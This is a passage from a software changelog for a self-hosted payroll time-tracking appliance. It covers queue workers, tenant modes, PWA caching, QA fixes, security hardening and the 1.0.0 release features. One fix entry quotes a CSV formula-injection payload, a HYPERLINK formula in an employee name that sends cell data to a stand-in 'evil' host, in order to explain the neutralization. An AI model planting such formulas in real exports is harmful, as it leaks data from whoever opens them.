  customers get a `redis:7-alpine` container in `docker-compose.yml`
  and `docker-compose.prod.yml` automatically; `WORKER_ROLE=all`
  default keeps scheduler+consumer in the API process so behavior is
  unchanged. Worker heartbeats land at
  `vpt:worker:heartbeat:<queue>:<host>:<pid>` with TTL; `/health`
  reports per-queue worker status.
- **Multi-arch GHCR images**: docker-publish workflow now builds for
  `linux/amd64` and `linux/arm64`. Apple-Silicon developers and
  Pi-class appliances get native binaries.
- **GHCR image rename (with backward-compat aliases)**:
  `ghcr.io/kisaesdevlab/vibe-payroll-time-server` and
  `vibe-payroll-time-client` are the new canonical image paths.
  Legacy `vibe-payroll-api` / `vibe-payroll-web` continue publishing
  in parallel for one minor-release cycle. `docker-compose.prod.yml`
  still references the legacy names; existing customers upgrade
  without action.

### Changed — Phase 14.1

- **`CORS_ORIGIN` → `ALLOWED_ORIGIN`** and
  **`MIGRATE_ON_BOOT` → `MIGRATIONS_AUTO`** for parity with sibling
  Vibe apps. Both old and new names are read; if only the legacy
  name is set, a single `[deprecated]` log line fires at boot. New
  name wins when both are set. Old names will be removed in a future
  minor release.
- **Standalone install adds Redis**: `scripts/appliance/install.sh`
  generates a `.env` containing `REDIS_URL=redis://redis:6379` and
  the prod compose pulls in the redis service. No operator action
  required on a fresh install.

### Removed — Phase 14.1

- **`node-cron` dependency**. The four schedulers replaced by BullMQ
  repeatable jobs. The `run*()` business functions in `services/`
  remained directly callable from a REPL or test for out-of-band
  sweeps.

### Added — Phase 14.2: TENANT_MODE + TZ/FLSA + AI/SMS env (PR 2)

- **`TENANT_MODE` env var** (`single` | `multi`, default `multi`).
  In `single` mode the API refuses to start if the database holds
  more than one active company — operators get a clear error
  instead of a multi-firm DB silently rendering as one. The
  `/api/v1/appliance/info` endpoint exposes `tenantMode` so the
  frontend can hide multi-firm UI affordances. Pair with `FIRM_NAME`
  to pre-fill the setup wizard's company name on first boot.
- **`employees.timezone`** column (nullable). Per-employee TZ
  override for multi-state firms with remote employees in different
  zones. Falls back to the firm timezone when null. The override is
  intentionally scoped to per-row display formatting ("you punched
  in at 9:00 AM in your time") and is NOT passed to the timesheet
  summary builder — pay-period boundaries, civil-day grouping, and
  FLSA workweek boundaries remain per-employer for legal
  correctness and to keep admin/employee views in sync. The column
  and resolver helper are plumbed; the per-row formatter ships in
  a follow-up PR.
- **DST regression tests**. New `shared/src/time-math/__tests__/dst.test.ts`
  pins:
  - 2025-03-09 spring-forward: a 01:30 → 03:30 wall-clock punch
    reports 3600 seconds (one real hour), not 7200.
  - 2025-11-02 fall-back: a 01:30 CDT → 01:30 CST punch reports
    3600 seconds, doesn't double-count the repeated wall-clock hour.
  - FLSA workweek boundaries stay 7 civil days through both
    transitions.
- **Non-Sunday workweek tests**. New tests confirm
  `companies.week_start_day` is honored across the OT engine — a
  Monday-start week puts the same Sunday in the previous workweek
  instead of the current one.

### Changed — Phase 14.2

- **AI env var rename**: `LLM_API_KEY` / `LLM_MODEL` /
  `LLM_ENDPOINT` are now the canonical names (matching sibling
  Vibe apps). Legacy `AI_API_KEY` / `AI_MODEL` / `AI_BASE_URL`
  continue to work; if only the legacy name is set, a single
  `[deprecated]` log line fires at boot. New name wins when both
  are set. `AI_PROVIDER_DEFAULT` keeps its current name. Old names
  will be removed in a future minor release.
- **`SMS_PROVIDER` env override**: appliance can now set
  `SMS_PROVIDER=textlinksms` (or the alias `textlink`) and have it
  used as the appliance-wide fallback when the
  `appliance_settings.sms_provider` DB column is unset. `none` is
  accepted and disables SMS for any flow without explicit
  per-company creds.

### Added — Phase 14.3: Appliance overlay + manifest + PWA (PR 3)

- **`docker-compose.appliance.yml`**: appliance overlay used by
  Vibe-Appliance (the parent product) to compose Vibe-Payroll-Time
  alongside other Vibe apps behind a shared Caddy ingress. Single-
  tenant (`TENANT_MODE=single`), shared Postgres + Redis via the
  parent's `vibe_net` external network, workers split into a
  dedicated `vibe-payroll-worker` container so a hot punch endpoint
  can't starve background work. Volumes bind under
  `/opt/vibe/data/apps/vibe-payroll-time/{uploads,exports,reports}`
  for Duplicati visibility.
- **`.appliance/manifest.json`**: appliance metadata with
  `emergencyPort: 5192`, `kiosk` block documenting the stable-URL
  guidance, `workers` block listing the four BullMQ queues, and a
  corrected `firstLogin` block describing the actual `/setup`
  setup-token wizard. Lists both new
  (`vibe-payroll-time-server` / `-client`) and legacy
  (`vibe-payroll-api` / `-web`) image names so the appliance
  installer can prefer new and fall back to legacy during the
  deprecation cycle.
- **PWA service worker rewritten**: the prior Phase-4 stub at
  `frontend/public/sw.js` is now a hand-rolled Workbox-style
  worker. Three caches keyed by build version
  (`payroll-time-shell-v<ver>`, `-assets-v<ver>`,
  `-roster-v<ver>`) so each release purges the previous on
  activate. Route-family strategies:
  - App shell + entry bundles → cache-first SWR
  - Static assets → cache-first long-lived
  - Roster / schedule reads → network-first with 30-second
    stale fallback (kiosk needs freshest roster, but a wifi blip
    shouldn't break punch-in)
  - Punch POSTs → network-only (Phase 5 offline queue plugs in
    here)
  - Cross-origin → pass-through
- **Build-version sentinel + entrypoint**:
  `frontend/docker-entrypoint.d/50-build-version.sh` substitutes
  `__VIBE_BUILD_VERSION__` in the SW from the `APP_VERSION`
  build-arg (semver tag in tagged builds, git SHA otherwise).
  Same pattern as the existing `40-base-path.sh`; sed-substituted
  at container startup.
- **Kiosk `?location=` query param plumbing**: new migration
  `20260420000038_kiosk_devices_location.js` adds a nullable
  `location_label` column to `kiosk_devices`. New endpoint
  `PATCH /api/v1/companies/:companyId/kiosks/:deviceId/location`
  sets the label. The kiosk URL takes the form
  `<base>/kiosk?location=<device-id>`; the label is a UI hint for
  operators with multiple kiosks.
- **HTTP-origin gates**: `frontend/src/lib/secure-context.ts`
  exposes a single `isSecureContext()` predicate. The kiosk root
  route renders an explainer page over plain HTTP instead of the
  kiosk UI; SW registration silently skips (rather than logging a
  cryptic browser error).

### Verified — Phase 14.3 emergency-access audit

- App middleware does not force HTTPS or require
  `X-Forwarded-Proto: https`.
- No host-header allowlist in app code (helmet's defaults are
  harmless over HTTP — browsers ignore HSTS on plain HTTP
  responses).
- `COOKIE_SECURE` is plumbed through env but unused (auth is
  bearer-token only); the appliance overlay sets it to `auto` so
  a future cookie middleware lands with the right behavior.
- New `src/http/routes/__tests__/ping.test.ts` regression test
  asserts `/api/v1/ping` returns 200 with no DB or Redis context.

### Fixed — Extreme QA pass

- **PWA manifest broke on deep SPA URLs**: `frontend/index.html` switched
  the manifest link from `/manifest.webmanifest` to `manifest.webmanifest`
  in the prior commit. With no `<base>` element the browser resolved
  the relative href against the document URL — a user landing on
  `/payroll/dashboard/employees/123` requested
  `/payroll/dashboard/employees/manifest.webmanifest`, which the SPA
  fallback served as `index.html`, breaking PWA install on every
  non-root entry point. Reverted to the absolute form so Vite rebases
  it via `base` at build time.
- **Multi-app `VITE_BASE_PATH` was a no-op**: `frontend/vite.config.ts`
  read the build var via Vite's `loadEnv()`, which only walks `.env*`
  files — not the parent shell. The Dockerfile and grouped overlay
  pass it as an `ARG → ENV` process variable, so the multi-app build
  was silently producing a single-app bundle and the Dockerfile's
  `mv dist/* dist-prefixed/payroll/` step then created
  `/payroll/index.html` referencing `/assets/...` paths that 404'd
  at the SPA's actual URL. Fall back to `process.env.VITE_BASE_PATH`.
- **Vite doesn't rebase `<link rel="manifest">`**: even with the
  absolute href, Vite's HTML asset rewriter only touches
  `rel="icon"` / `stylesheet` / scripts. Added a `transformIndexHtml`
  hook in the manifest plugin that rewrites the href to
  `${basePath}manifest.webmanifest` so single- and multi-app builds
  both produce a working URL.
- **Retention sweep never pruned export CSVs**: `payroll-exports/engine.ts`
  writes to `EXPORTS_DIR/<companyId>/<file>`, but `retention.ts` did a
  flat `readdir` and `isFile()`-rejected the company subdirectories.
  Disk grew unbounded since the per-company-subdir refactor. Now walks
  one level deep; legacy flat-layout files still pruned in place.
- **Notification email leaked Mustache markup**: the template renderer
  only handled `{{key}}` interpolation, so the
  `correction_request_decided` HTML email shipped raw
  `{{#reviewNote}}<p>Note: …</p>{{/reviewNote}}` text to managers when
  no review note was supplied. Added a section-tag pre-pass; whitespace-
  only values treated as missing; HTML escaping preserved.
- **License middleware coverage gap**: `enforceLicense` was only on
  `/punch/*`, `/manual-entries/*`, `/kiosk/*`. Per BUILD_PLAN, an expired
  license must block "no edits, no approvals" — but timesheet entry
  create/edit/delete, period approve/unapprove, correction-request
  decisions, and AI nl-correction-apply could all bypass it. Now applied
  to all six routes. Short-circuits when `LICENSING_ENFORCED=false` (v1
  default) so no runtime change today; flipping the env flag closes
  the hole.
- **CSV formula injection in payroll exports + reports**: `csv.ts:formatCell`
  and `csv-stream.ts:csvCell` only RFC-4180-quoted `,"\r\n` and let cells
  starting with `= + - @ \t \r` pass through. An employee whose first name
  was `=HYPERLINK("http://evil/?x="&A1,…)` would exfiltrate a co-worker's
  cell when the CPA admin opened the payroll-relief CSV in Excel. Now
  prefixes a single quote on those leads to neutralize formula evaluation
  per OWASP guidance. Costs a cosmetic `'-7` on naturally-negative numeric
  cells; no payroll field emits negatives in v1.
- **Outbound HTTP fetches had no timeout**: `emailit-client.ts`,
  `textlinksms-client.ts`, and `licensing/heartbeat.ts` all called
  `fetch(url, init)` with no `AbortSignal.timeout`. A stuck TLS handshake
  to an upstream provider would block the every-5-minutes missed-punch
  cron / nightly heartbeat indefinitely. Added 15 s ceiling for the
  SMS+email clients (covers their p99) and 10 s for the heartbeat
  (offline-tolerant by design). Distinguishes timeout from generic
  network error in the thrown message so operator logs are actionable.
- **4 regression-test files** lock in the above:
  `notifications/__tests__/templates.test.ts`,
  `__tests__/retention-export-files.test.ts`,
  `payroll-exports/__tests__/csv.test.ts`. Adds 25 new unit tests; full
  suite stable at 251 passing (247 backend + 4 frontend).

### Fixed — Production-readiness audit

- **Payroll exports persisted across upgrades**: `docker-compose.prod.yml`
  now mounts a named `exports` volume at `/app/exports`. Before this,
  `update.sh` recreated the api container and orphaned every CSV — the
  `payroll_exports` rows survived but the files were gone, so re-download
  from the export history returned 404. The image's `/app/exports` is
  pre-created as `vibept:vibept` so the non-root api process can mkdir
  per-company subdirectories on first export
- **WAL archive directory pre-chowned to postgres uid 70**: `install.sh`
  now creates `${WAL_ARCHIVE_DIR:-/var/backups/vibept-wal}` with `70:70`
  ownership before bringing the stack up. Without this, docker auto-
  creates the host bind-mount as `root:root` and Postgres' `archive_command`
  silently fails — WAL files pile up in `pg_wal` until the volume fills
  and the database stops accepting writes
- **Install/update scripts no longer call `docker compose build`**: prod
  Compose has no `build:` directives, so the build step was a no-op that
  computed and exported `APP_VERSION` / `GIT_SHA` / `BUILD_DATE` build
  args nothing consumed. `install.sh` and `update.sh` now `pull` instead
  of `build`. `update.sh`'s function rename `build_images` → `pull_images`
  is internal-only
- **CI now actually runs the integration suite**: previously the workflow
  created database `vibept` while `backend/vitest.config.ts` defaults the
  test DB to `vibept_test` on port `5437`. Result: every integration test
  silently `skipIf(!dbReachable)`'d on a hidden hole. CI now publishes
  postgres on `5437`, creates `vibept_test`, runs migrations against it,
  then runs the suite. The 120 integration tests that previously skipped
  in CI now execute

### Changed — Vibe distribution-plan alignment

- Compose services renamed to follow the Vibe distribution convention
  (`vibe-distribution-plan.md`): `backend` → `api`, `frontend` → `web`.
  Container names follow: `vibept-backend` → `vibept-api`,
  `vibept-frontend` → `vibept-web`. Operators using the in-repo
  `scripts/get.sh` installer pick up the rename automatically on next
  update; the rollback-tag pair is now `vibept-rollback-{api,web}:previous`.
- GHCR images renamed: `ghcr.io/kisaesdevlab/vibept-backend` →
  `vibe-payroll-api`, `ghcr.io/kisaesdevlab/vibept-frontend` →
  `vibe-payroll-web`. The same tag scheme (`:latest`, `:X.Y.Z`,
  `:main`, `:sha-<short>`) applies. Existing image tags under the old
  names remain in GHCR; CI now publishes to the new names only.
- `docker-compose.dev.yml` renamed to `docker-compose.yml` so a fresh
  clone runs the dev stack with `docker compose up`. Default Postgres
  host port shifted from `5432` → `5437` and pgAdmin from `5050` →
  `5052` so multiple Vibe apps' DBs can coexist on the same dev
  workstation. Override `POSTGRES_PUBLISH_PORT` / `PGADMIN_PUBLISH_PORT`
  in `.env` if you need the legacy ports.
- New `docker-compose.grouped.yml` overlays `docker-compose.yml` to
  build api + web from source, join an externally-managed
  `vibe_ingress` network, and serve the SPA under `/payroll/`. Used to
  test multi-app deployment shape locally; see README.
- New `VITE_BASE_PATH` build arg + Vite `base` plumbing. PWA manifest
  is now emitted dynamically from the resolved base path (no static
  `frontend/public/manifest.webmanifest`). Service-worker registration
  uses `import.meta.env.BASE_URL` so it works under any prefix.
- Backend env schema accepts `COOKIE_PATH` and `COOKIE_SECURE`. Currently
  no-ops (auth is bearer-token); plumbed for a future cookie middleware.
- `docker-compose.prod.yml` no longer carries `build:` directives —
  prod is image-pull only. Build from source via the grouped overlay.

### Added — Cross-company admin + account recovery + release hardening

- **Cross-company users view** (`/appliance/users`): SuperAdmin-only matrix-style
  editor lists every user account on the appliance with their memberships and
  roles. Bulk-reconcile endpoint diffs desired-vs-current memberships in one
  atomic transaction (`POST /admin/users/:userId/memberships`)
- **Account recovery without current password**: magic-link sign-in mints a
  session tagged `authMethod: 'magic_link'`; `POST /auth/set-password`
  accepts a new password without the current one for those sessions. Regular
  `POST /auth/change-password` still requires the current password
- **User-level phone + verification** (`/me/phone`): separate from per-company
  `employees.phone`. Uses the appliance-level SMS provider so SuperAdmins can
  verify without a company context. Magic-link-by-SMS accepts either the
  user-level phone OR any verified employee phone
- **Cloudflare tunnel management** (`/admin/tunnel`): enable/disable + token
  rotation via a control-file pattern. Host-side systemd path unit watches
  `update-control/tunnel-request.json` and reconciles the compose profile
- **Custom appliance branding**: operator-set display name flows through
  TopBar, login page, emails, SMS, and diagnostic test sends via
  `getResolvedDisplayName()` — no more UUIDs in customer-facing messages
- **Appliance health dashboard "Seed demo" button**: idempotent demo-company
  install with six employees and two weeks of entries
- Timezone dropdown in the setup wizard + per-company settings (IANA list
  with US-pinned defaults)
- SuperAdmin phone entry during first-run setup
- Kiosk pairing card moved from Employees → Kiosks tab

### Changed

- **`memberships` now carry `isEmployee`**: the TopBar's "My time" / "Timesheet"
  links only render for users with an active `employees` row; the punch
  endpoints still reject 403 server-side, but the UI no longer surfaces a
  dead-end link for admin-only SuperAdmins
- **Notification providers**: EmailIt upgraded to v2 API (`from` as
  `"Name <email>"` string, `to` as string). TextLinkSMS corrected to
  `phone_number` / `text` body fields with outcome signalled via JSON
  `body.ok` (HTTP always 200)
- **E.164 normalization at every phone write boundary**: `normalizeToE164()`
  canonicalizes before store so `"(417) 737-7937"` and `"+14177377937"` route
  identically through TextLinkSMS's paired Android SIM (which silently drops
  non-E.164)
- **Interactive notifications bypass `NOTIFICATIONS_DISABLED`**: magic-link,
  password reset, and phone verification always send regardless of the
  background-send stub flag
- **Setup gate hardened**: `installation_id` WHERE-guard on first write PLUS
  an `anySuperAdminHasExisted()` check closes the "disable the sole admin to
  reopen the wizard" backdoor
- **Magic-link origin** is now derived from the client's `window.location`
  validated against the `CORS_ORIGIN` whitelist, so links no longer point at
  the backend port (`:4000`) in dev or the internal Caddy host in prod
- **Frontend on port 5180** (was 5173) to avoid collision with Vibe MyBooks
  on CPA-firm workstations that run both
- **`apiFetch` handles 204 No Content**: empty-body 2xx responses now
  resolve cleanly instead of failing JSON parse

### Security

- **Notification log redaction**: `notifications_log.payload` now stores
  `{ redacted: true }` for `magic_link` / `password_reset` /
  `phone_verification` rows instead of the rendered SMS body. A
  CompanyAdmin with log access can no longer copy another user's magic link
  out of the log and sign in as them
- **Template HTML escaping**: interpolated template vars (`firstName`,
  `reason`, `reviewNote`, custom `appName`) are HTML-escaped when rendered
  into email HTML. Template tags themselves remain trusted
- **Offline queue clears on user switch**: if the logged-in user id changes,
  the pending-punch IndexedDB store is cleared so a shared-device logout →
  new-user login can't flush the prior user's queued punches under the new
  session
- **Offline queue drain guarded against concurrent runs**: a boot tick, an
  `online` event, and an authStore subscriber tick firing within a few ms
  would each have read the pending set before the others deleted their
  items, double-posting the same punch
- Runtime guard `assertPointedAtTestDb()` in every integration-test
  `beforeAll` — prevents integration tests from accidentally truncating the
  dev DB when the vitest env override misses

### Added — Phase 4.5 QR badge authentication

- Employees gain four nullable badge columns (`badge_token_hash`,
  `badge_issued_at`, `badge_revoked_at`, `badge_version`) and a partial
  unique index on `(company_id, badge_token_hash) WHERE badge_revoked_at IS NULL`
- `company_settings.kiosk_auth_mode` ENUM (`pin` | `qr` | `both`, default `pin`)
- New `badge_events` table (issue / revoke / scan_success / scan_failure)
- Badge token format `vpt1.{companyId}.{employeeId}.{version}.{nonce}.{hmac}`;
  HMAC-SHA256 truncated to 128 bits, keyed via new optional `BADGE_SIGNING_SECRET`
  env var (HKDF-derived from `SECRETS_ENCRYPTION_KEY` if unset)
- `issueBadge` / `revokeBadge` / `bulkIssueBadges` / `verifyBadge` service
  with per-kiosk scan rate limit (20 scans/min → 60 sec cooldown)
- Admin API: `POST /employees/:id/badge/issue`, `/revoke`;
  `GET /employees/:id/badge`, `/badge/events`;
  `POST /employees/bulk-badges` returns the rendered print sheet
- Kiosk API: `POST /kiosk/scan` returns the same `KioskEmployeeContext` shape
  as PIN verify; `GET /kiosk/me` now includes the current `kiosk_auth_mode`
- Frontend kiosk UI renders `BadgeScanner` (zxing + getUserMedia) when auth
  mode is `qr` or `both`, with PIN fallback link in `both`
- Admin UI: Employees roster gets a Badge column + row-select + bulk Issue
  action; the employee drawer gains Issue / Reissue / Revoke + last-10-event
  panel; Company settings → Punch rules radio for the mode
- Docs: `docs/kiosk-setup.md`, `docs/security.md`, `docs/admin-guide.md` all
  gained dedicated badge sections
- Tests: 13 new unit tests (badge HMAC + lockout) and 8 integration tests
  covering issue / reissue / revoke / cross-company / tamper / version /
  rate-limit paths

### Changed

- `PairKioskResponse` and `GET /kiosk/me` include `kioskAuthMode` so a
  tablet re-renders to the right screen without re-pairing when an admin
  flips the setting
- `backend/migrations/package.json` declares the migrations folder as
  CommonJS so knex can load the ESM-parent-package migrations natively
- `backend/src/db/knex.ts` resolves the migrations directory via
  `fileURLToPath` to avoid Windows double-prefix path bugs

## [1.0.0] — 2026-04-20

Initial public release. Self-hosted, multi-tenant employee time-tracking
appliance targeting CPA firms (internal-use free) and CPA firms reselling
to small-business clients (commercial tier).

### Added

**Appliance (Phase 0–1)**

- Docker Compose production stack with profiles for public, Cloudflare Tunnel,
  and Tailscale Funnel ingress
- Caddy reverse proxy with automatic TLS for the public profile
- Installer, updater, and backup scripts for Ubuntu Server 24.04 on the
  GMKtec NucBox M6 reference hardware

**Core domain (Phase 2–5)**

- Multi-tenant model: one appliance, many companies, row-level isolation at
  the service layer via explicit `companyId` scoping
- Punch engine with single chokepoint, `pg_advisory_xact_lock` per employee,
  partial unique index on open entries, append-only audit
- Four auth surfaces: SuperAdmin, CompanyAdmin/Supervisor, personal-device
  PWA (magic link), kiosk with 4–6 digit PIN
- Offline queue for PWA + kiosk punches via IndexedDB + clock-skew detection
- Kiosk pairing with 8-digit codes and device tokens

**Timesheets + pay periods (Phase 6–8)**

- Raw-punch-derived durations, weekly/bi-weekly/semi-monthly/monthly pay
  periods, FLSA 40-hour weekly OT
- Company rounding policies applied at render time
- 5 built-in reports: time card, hours by period, hours by job, overtime,
  audit trail — all streaming CSV
- Employee correction-request flow → supervisor/admin approve path

**Payroll exports (Phase 9)**

- Four formats: Payroll Relief, Gusto, QBO Payroll, Generic CSV
- Preflight with open-shift + payroll-code checks
- Per-export history with redownload

**Notifications (Phase 10)**

- EmailIt.com as the default email transport (fetch-based, per-company BYO
  API key with appliance-wide fallback)
- Twilio SMS with 6-digit phone verification, per-employee opt-in
- Missed-punch reminders + correction-event notifications
- Notifications log with filtering by status / channel

**AI (Phase 11)**

- Multi-provider abstraction: Anthropic, OpenAI-compatible, Ollama
- Natural-language timesheet corrections with diff-preview-first UX
- Support chat bot (RAG over bundled user docs, zero write capability)
- Per-company enable/disable; when off, no provider is called

**Licensing (Phase 12)**

- RS256 JWT verification from `kisaes-license-portal`
- Per-company states: `internal_free | trial | licensed | grace | expired`
- Master `LICENSING_ENFORCED` flag (**off by default** — v1 ships pre-live)
- Grace period does not block reads or exports; expired blocks mutations only

**Ops + release (Phase 13)**

- Level-1 PostgreSQL WAL archiving
- Level-3 weekly S3 backup script (rclone-based, any S3-compatible remote)
- Level-4 on-demand per-company export-everything ZIP (SuperAdmin)
- Restore script + quarterly restore drill doc
- Nightly retention sweep (auth events, notifications log, AI usage, export files)
- SuperAdmin appliance health endpoint + dashboard
- Operator + user documentation:
  `admin-guide`, `employee-guide`, `kiosk-setup`, `integrations`, `security`,
  `security-review`, `restore`, `troubleshooting`
- Print-to-PDF report flow (`@media print` CSS + Print button)

### Security

- AES-256-GCM envelope encryption for stored secrets, v1 envelope format
  (`v1.iv.tag.ct`, base64url)
- bcrypt cost 12 for user passwords, cost 10 for kiosk PINs
- HKDF-derived HMAC-SHA256 PIN fingerprint for O(1) kiosk lookup without
  widening bcrypt surface
- JWT access (15 min HS256) + refresh (30 day, SHA-256 hashed, atomic rotate)
- Zod validation on every HTTP body / query param
- helmet + CORS + rate-limiting on all auth-facing routes

### Known limitations (explicit non-goals for v1)

- No payroll processing — exports only
- No scheduling (shifts, trades, availability)
- No GPS / geofencing / photos / biometrics — auth-based anti-buddy-punching only
- No rate / wage data — hours only
- No state-specific OT rules beyond federal FLSA 40-hour
- No native iOS / Android app — PWA only
- No GL / accounting integration with Vibe MyBooks / Vibe TB

See `BUILD_PLAN.md` for the roadmap beyond v1.
